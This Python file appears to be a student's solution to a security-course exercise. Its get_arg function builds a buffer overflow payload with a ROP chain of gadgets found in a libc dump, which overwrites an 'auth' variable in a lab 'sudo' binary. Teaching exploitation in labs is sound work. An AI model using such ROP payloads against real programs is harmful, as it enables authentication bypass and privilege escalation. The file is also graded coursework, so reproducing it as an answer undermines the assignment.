import os
import sys
import base64

import addresses
from infosec.core import assemble
from search import GadgetSearch
import struct

PATH_TO_SUDO = './sudo'
LIBC_DUMP_PATH = './libc.bin'


def get_arg() -> bytes:
    """
    This function returns the (pre-encoded) `password` argument to be sent to
    the `sudo` program.

    This data should cause the program to execute our ROP Write Gadget, modify the
    `auth` variable and print `Victory!`. Make sure to return a `bytes` object
    and not an `str` object.

    NOTES:
    1. Use `addresses.AUTH` to get the address of the `auth` variable.
    2. Don't write addresses of gadgets directly - use the search object to
       find the address of the gadget dynamically.

    WARNINGS:
    0. Don't delete this function or change it's name/parameters - we are going
       to test it directly in our tests, without running the main() function
       below.

    Returns:
         The bytes of the password argument.
    """
    offset = 135
    search = GadgetSearch(LIBC_DUMP_PATH)
    pop_eax = search.find('POP eax')
    pop_edx = search.find('POP edx')
    mov_to_address = search.find('MOV [eax], edx')
    password = b'a'*offset + struct.pack('<IIIIII', pop_eax, addresses.AUTH, pop_edx, 1, mov_to_address, addresses.MAIN) 
    return password
    raise NotImplementedError()


def main(argv):
    # WARNING: DON'T EDIT THIS FUNCTION!
    # NOTE: os.execl() accepts `bytes` as well as `str`, so we will use `bytes`.
    os.execl(PATH_TO_SUDO, PATH_TO_SUDO, base64.b64encode(get_arg()))


if __name__ == '__main__':
    main(sys.argv)
